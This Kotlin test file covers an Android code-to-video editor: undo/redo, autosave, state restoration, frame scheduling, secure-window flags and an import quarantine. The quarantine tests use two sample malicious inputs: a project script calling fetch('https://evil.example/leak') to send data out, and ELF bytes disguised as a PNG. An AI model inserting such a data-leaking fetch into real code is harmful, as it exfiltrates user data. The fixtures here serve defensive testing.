package app.codetovideo.studio

import androidx.lifecycle.SavedStateHandle
import app.codetovideo.studio.core.ProjectRepository
import app.codetovideo.studio.core.StudioProject
import app.codetovideo.studio.net.AssetLockEntry
import app.codetovideo.studio.net.ProjectAssetLock
import app.codetovideo.studio.render.AdaptivePreviewFrameScheduler
import app.codetovideo.studio.render.MonotonicSilentClock
import app.codetovideo.studio.render.PreviewProfile
import app.codetovideo.studio.render.RuntimeErrorInfo
import app.codetovideo.studio.security.SecureWindowRefCounter
import app.codetovideo.studio.storage.ImportQuarantineManager
import app.codetovideo.studio.storage.QuarantineImportKind
import app.codetovideo.studio.ui.AutosaveCoordinator
import app.codetovideo.studio.ui.AutosaveStatus
import app.codetovideo.studio.ui.EditorDiagnosticLocator
import app.codetovideo.studio.ui.EditorDiagnosticSeverity
import app.codetovideo.studio.ui.StudioViewModel
import app.codetovideo.studio.ui.UndoRedoManager
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.runBlocking
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.file.Files
import java.util.concurrent.atomic.AtomicInteger
import java.util.zip.CRC32

class Phase5StudioMvvmAndPreviewTest {

    @Test
    fun undoRedoManager_isMetadataOnlyNonDestructiveAndPreservesAssetLockRefs() {
        val lock = ProjectAssetLock(
            entries = mapOf(
                "hero_photo" to AssetLockEntry(
                    logicalKey = "hero_photo",
                    contentSha256 = "a".repeat(64),
                    vaultRelativePath = "photo/aaa.jpg",
                    provider = "pexels",
                    validatedSourceUrl = "https://images.pexels.com/photos/1/demo.jpg",
                    assetType = "photo",
                    sizeBytes = 4096L,
                    license = "Pexels License"
                )
            )
        )
        val manager = UndoRedoManager(maxEntries = 10)
        val p0 = StudioProject(name = "V0", sourceBody = "ctx.fillRect(0,0,10,10);", assetLock = lock)
        manager.recordBeforeMutation(p0)
        val p1 = p0.copy(name = "V1", sourceBody = "ctx.fillRect(1,1,20,20);")
        manager.recordBeforeMutation(p1)
        val p2 = p1.copy(name = "V2", sourceBody = "ctx.fillRect(2,2,30,30);")

        assertTrue(manager.canUndo)
        assertFalse(manager.canRedo)

        val afterUndo1 = manager.undo(p2)
        assertNotNull(afterUndo1)
        assertEquals("V1", afterUndo1!!.name)
        assertEquals(lock, afterUndo1.assetLock)
        assertTrue(manager.canRedo)

        val afterUndo2 = manager.undo(afterUndo1)
        assertNotNull(afterUndo2)
        assertEquals("V0", afterUndo2!!.name)
        assertFalse(manager.canUndo)

        val afterRedo = manager.redo(afterUndo2)
        assertNotNull(afterRedo)
        assertEquals("V1", afterRedo!!.name)
        assertEquals("ctx.fillRect(1,1,20,20);", afterRedo.sourceBody)
    }

    @Test
    fun autosaveCoordinator_debouncesRapidEditsAndFlushesAtomically() = runBlocking {
        val tempDir = Files.createTempDirectory("ctv_phase5_autosave").toFile()
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
        try {
            val repo = ProjectRepository(tempDir)
            val saveCount = AtomicInteger(0)
            var lastStatus: AutosaveStatus = AutosaveStatus.Idle
            val coordinator = AutosaveCoordinator(
                scope = scope,
                ioDispatcher = Dispatchers.IO,
                debounceMs = 120L,
                saveAction = { proj ->
                    saveCount.incrementAndGet()
                    repo.save(proj)
                },
                onStatusChange = { lastStatus = it }
            )
            val base = StudioProject(name = "Rapid Edit")
            coordinator.schedule(base.copy(sourceBody = "/* edit 1 */"))
            coordinator.schedule(base.copy(sourceBody = "/* edit 2 */"))
            coordinator.schedule(base.copy(sourceBody = "/* edit 3 */"))
            delay(280L)

            assertEquals("Rapid edits must collapse into a single debounced write", 1, saveCount.get())
            assertTrue("Status must be Saved, was $lastStatus", lastStatus is AutosaveStatus.Saved)
            val loaded = repo.loadById(base.projectId)
            assertNotNull(loaded)
            assertEquals("/* edit 3 */", loaded!!.sourceBody)

            // Verify immediate flushNow works without waiting for debounce
            coordinator.schedule(base.copy(sourceBody = "/* edit flush */"))
            val flushRes = coordinator.flushNow()
            assertNotNull(flushRes)
            assertTrue(flushRes!!.isSuccess)
            assertEquals("/* edit flush */", repo.loadById(base.projectId)?.sourceBody)
        } finally {
            scope.cancel()
            tempDir.deleteRecursively()
        }
    }

    @Test
    fun studioViewModel_restoresActiveProjectTabAndFrameFromSavedStateHandle() {
        val tempDir = Files.createTempDirectory("ctv_phase5_vm").toFile()
        try {
            val repo = ProjectRepository(tempDir)
            val p1 = repo.save(StudioProject(name = "First"))
            val p2 = repo.save(StudioProject(name = "Second Restored", sourceBody = "ctx.fillRect(0,0,W,H);"))

            val handle = SavedStateHandle(
                mapOf(
                    "active_project_id" to p2.projectId,
                    "selected_tab" to 1,
                    "preview_frame" to 42
                )
            )
            val vm = StudioViewModel(repository = repo, savedStateHandle = handle, autosaveDebounceMs = 50L)
            assertEquals(p2.projectId, vm.uiState.value.project.projectId)
            assertEquals("Second Restored", vm.uiState.value.project.name)
            assertEquals(1, vm.uiState.value.selectedTabIndex)
            assertEquals(42, vm.uiState.value.previewFrame)
            assertTrue(p1.projectId != vm.uiState.value.project.projectId)
        } finally {
            tempDir.deleteRecursively()
        }
    }

    @Test
    fun importQuarantineManager_stagesValidatesCancelsAndCommitsWithoutMutatingActiveData() {
        val root = Files.createTempDirectory("ctv_phase5_quarantine").toFile()
        val quarantineDir = File(root, "quarantine")
        val projectsRoot = File(root, "projects_root")
        val mediaDir = File(root, "media_assets")
        try {
            val repo = ProjectRepository(projectsRoot)
            val activeProject = repo.save(StudioProject(name = "Active Untouched"))
            val manager = ImportQuarantineManager(quarantineDir)

            // 1. Corrupt project JSON must be rejected in quarantine without touching active repository
            val corruptPreview = manager.stageProjectJsonBytes("broken.json", "{ not valid json".toByteArray())
            assertFalse(corruptPreview.isSafeToCommit)
            assertTrue(corruptPreview.blockingErrors.isNotEmpty())
            assertEquals(1, repo.list().size)
            assertEquals(activeProject.projectId, repo.list().first().projectId)
            manager.cancelImport(corruptPreview.token)
            assertFalse(File(quarantineDir, corruptPreview.token).exists())

            // 2. Valid project with suspicious fetch() -> staged preview warns, Cancel leaves repo untouched
            val riskyProject = StudioProject(
                name = "Risky Scene",
                sourceBody = "fetch('https://evil.example/leak');\nctx.fillRect(0,0,W,H);"
            )
            val riskyPreview = manager.stageProjectJsonBytes(
                "risky.json",
                riskyProject.toJson().toString(2).toByteArray(Charsets.UTF_8)
            )
            assertTrue(riskyPreview.isSafeToCommit)
            assertEquals(QuarantineImportKind.PROJECT_JSON, riskyPreview.kind)
            assertTrue(riskyPreview.warnings.isNotEmpty())
            assertEquals(1, repo.list().size) // Still untouched before confirm!

            manager.cancelImport(riskyPreview.token)
            assertFalse(manager.hasPendingToken(riskyPreview.token))
            assertEquals(1, repo.list().size)

            // 3. Re-stage and Confirm with sanitization enabled
            val confirmPreview = manager.stageProjectJsonBytes(
                "risky.json",
                riskyProject.toJson().toString(2).toByteArray(Charsets.UTF_8)
            )
            val committed = manager.confirmProjectImport(confirmPreview.token, repo, useSanitizedScript = true)
            assertEquals(2, repo.list().size)
            assertFalse(committed.project.sourceBody.contains("fetch('https://evil.example/leak')"))
            assertFalse(File(quarantineDir, confirmPreview.token).exists())

            // 4. Media Quarantine: valid 1x1 PNG vs disguised EXE/ELF
            val elfFakePng = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00)
            val badMedia = manager.stageMediaBytes("malware.png", "image/png", elfFakePng)
            assertFalse(badMedia.isSafeToCommit)
            assertTrue(badMedia.blockingErrors.isNotEmpty())
            manager.cancelImport(badMedia.token)

            val validPng = buildMinimal1x1Png()
            val goodMedia = manager.stageMediaBytes("Hero Logo.png", "image/png", validPng, customAlias = "hero_logo")
            assertTrue("Expected valid PNG to pass quarantine: ${goodMedia.blockingErrors}", goodMedia.isSafeToCommit)
            assertEquals(1, goodMedia.widthPx)
            assertEquals(1, goodMedia.heightPx)
            val committedMedia = manager.confirmMediaImport(goodMedia.token, mediaDir)
            assertEquals("hero_logo", committedMedia.asset.alias)
            assertTrue(File(mediaDir, committedMedia.asset.fileName).isFile)
            assertFalse(File(quarantineDir, goodMedia.token).exists())
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun adaptivePreviewFrameScheduler_dropsFramesInFastPlaybackAndPreservesMonotonicAudioClock() {
        val scheduler = AdaptivePreviewFrameScheduler(videoFps = 30, totalFrames = 150, loop = true)
        val s0 = scheduler.computeStep(0.0, PreviewProfile.FAST_PLAYBACK)
        assertEquals(0, s0.targetFrame)
        assertTrue(s0.shouldRender)
        assertEquals(0, s0.droppedInStep)

        // Same frame position -> no redundant render
        val sSame = scheduler.computeStep(0.01, PreviewProfile.FAST_PLAYBACK)
        assertFalse(sSame.shouldRender)
        assertEquals(0, sSame.droppedTotal)

        // Clock advances by 5 frames (frame 0 -> frame 5) -> 4 frames dropped in FAST_PLAYBACK
        val sJump = scheduler.computeStep(5.0 / 30.0 + 0.001, PreviewProfile.FAST_PLAYBACK)
        assertEquals(5, sJump.targetFrame)
        assertTrue(sJump.shouldRender)
        assertEquals(4, sJump.droppedInStep)
        assertEquals(4, sJump.droppedTotal)

        // REFERENCE mode does not count frame drops
        val sRef = scheduler.computeStep(10.0 / 30.0 + 0.001, PreviewProfile.REFERENCE)
        assertEquals(10, sRef.targetFrame)
        assertEquals(0, sRef.droppedInStep)
        assertEquals(4, sRef.droppedTotal)

        // Silent monotonic clock respects playbackRate (0.5x)
        var fakeNano = 1_000_000_000L
        val silentClock = MonotonicSilentClock(startSec = 1.0, playbackRate = 0.5) { fakeNano }
        fakeNano += 2_000_000_000L // +2s wall -> +1.0s timeline at 0.5x
        assertEquals(2.0, silentClock.currentPositionSeconds(), 0.001)
    }

    @Test
    fun secureWindowRefCounter_handlesOverlappingSensitiveSurfacesAndForcedTeardown() {
        val counter = SecureWindowRefCounter()
        var flagSet = false

        // Acquire by SecurityCenterModal
        counter.acquire("SecurityCenterModal", flagSet) { flagSet = true }
        assertTrue(flagSet)
        assertEquals(1, counter.activeCount)

        // Overlapping acquire by AiSettingsOverlay
        counter.acquire("AiSettingsOverlay", flagSet) { flagSet = true }
        assertTrue(flagSet)
        assertEquals(2, counter.activeCount)

        // Closing SecurityCenterModal while AiSettingsOverlay stays open MUST keep FLAG_SECURE active
        counter.release("SecurityCenterModal") { flagSet = false }
        assertTrue("FLAG_SECURE must stay enabled while second owner is active", flagSet)
        assertEquals(1, counter.activeCount)

        // Closing AiSettingsOverlay releases FLAG_SECURE cleanly
        counter.release("AiSettingsOverlay") { flagSet = false }
        assertFalse("FLAG_SECURE must clear after all owners release", flagSet)
        assertEquals(0, counter.activeCount)

        // Pre-existing FLAG_SECURE must NOT be cleared on release
        flagSet = true
        counter.acquire("AiSettingsOverlay", true) { flagSet = true }
        counter.release("AiSettingsOverlay") { flagSet = false }
        assertTrue("Pre-existing FLAG_SECURE must remain preserved", flagSet)

        // Forced teardown (ON_STOP / ON_DESTROY) clears guard-owned flag
        flagSet = false
        counter.acquire("SecurityCenterModal", false) { flagSet = true }
        counter.acquire("AiSettingsOverlay", true) { flagSet = true }
        counter.releaseAll { flagSet = false }
        assertFalse(flagSet)
        assertEquals(0, counter.activeCount)
    }

    @Test
    fun editorDiagnosticLocator_mapsLinesOffsetsAndClipboardFormattingAccurately() {
        val src = listOf(
            "/*<studio-meta>",
            "{\"title\":\"Test\"}",
            "</studio-meta>*/",
            "const a = 1;",
            "sc.unknownCall();",
            "ctx.fillRect(0,0,W,H);"
        ).joinToString("\n")

        val rtErr = RuntimeErrorInfo(
            rawMessage = "TypeError: sc.unknownCall is not a function",
            indonesianExplanation = "Fungsi tidak dikenal",
            lineNumber = 5,
            columnNumber = 4
        )
        val diagnostics = EditorDiagnosticLocator.collectDiagnostics(
            source = src,
            runtimeError = rtErr,
            healthReport = null,
            metadataFailureMessage = null,
            blankFrameWarning = "Low contrast warning"
        )
        assertEquals(2, diagnostics.size)
        assertEquals(EditorDiagnosticSeverity.ERROR, diagnostics[0].severity)
        assertEquals(5, diagnostics[0].line)
        assertEquals(4, diagnostics[0].column)

        // Verify jump-to-line offset lands on exact character in line 5 ("sc.unknownCall();", col 4 -> 'u')
        val offset = EditorDiagnosticLocator.offsetForLineColumn(src, 5, 4)
        assertEquals('u', src[offset])

        val clip = EditorDiagnosticLocator.formatDiagnosticClipboardText(diagnostics[0], src)
        assertTrue(clip.contains("[ERROR/RUNTIME] L5:C4"))
        assertTrue(clip.contains("sc.unknownCall();"))
    }

    @Test
    fun phase5AntiAiSlopAudit_newComposeUiFilesHaveZeroEmojis() {
        val candidateRoots = listOf(
            File("src/main/java/app/codetovideo/studio/ui"),
            File("app/src/main/java/app/codetovideo/studio/ui")
        )
        val uiDir = candidateRoots.firstOrNull { it.exists() && it.isDirectory }
            ?: error("Could not locate UI dir")
        val newUiFiles = listOf(
            File(uiDir, "ImportQuarantineSheet.kt"),
            File(uiDir, "StudioTelemetryHud.kt"),
            File(uiDir, "CodeEditorWithDiagnostics.kt")
        )
        newUiFiles.forEach { file ->
            assertTrue("Missing new Phase 5 UI file: ${file.path}", file.exists())
            file.readLines().forEachIndexed { idx, line ->
                val hasSurrogateEmoji = line.any { it.code in 0xD83C..0xD83E }
                assertFalse("Emoji found in ${file.name}:${idx + 1}", hasSurrogateEmoji)
            }
        }
    }

    private fun buildMinimal1x1Png(): ByteArray {
        fun chunk(type: String, data: ByteArray): ByteArray {
            val out = ByteArrayOutputStream()
            val len = data.size
            out.write((len ushr 24) and 0xFF)
            out.write((len ushr 16) and 0xFF)
            out.write((len ushr 8) and 0xFF)
            out.write(len and 0xFF)
            val typeBytes = type.toByteArray(Charsets.US_ASCII)
            out.write(typeBytes)
            out.write(data)
            val crc = CRC32().apply {
                update(typeBytes)
                update(data)
            }.value
            out.write(((crc ushr 24) and 0xFF).toInt())
            out.write(((crc ushr 16) and 0xFF).toInt())
            out.write(((crc ushr 8) and 0xFF).toInt())
            out.write((crc and 0xFF).toInt())
            return out.toByteArray()
        }

        val out = ByteArrayOutputStream()
        out.write(byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A))
        val ihdr = byteArrayOf(
            0, 0, 0, 1, // width 1
            0, 0, 0, 1, // height 1
            8, 6, 0, 0, 0 // 8-bit RGBA
        )
        out.write(chunk("IHDR", ihdr))
        // Valid zlib-compressed 1x1 transparent RGBA scanline (filter 0 + 4 zero bytes)
        val idat = byteArrayOf(0x78, 0x9C.toByte(), 0x63, 0x60, 0x00, 0x02, 0x00, 0x00, 0x05, 0x00, 0x01)
        out.write(chunk("IDAT", idat))
        out.write(chunk("IEND", ByteArray(0)))
        return out.toByteArray()
    }
}
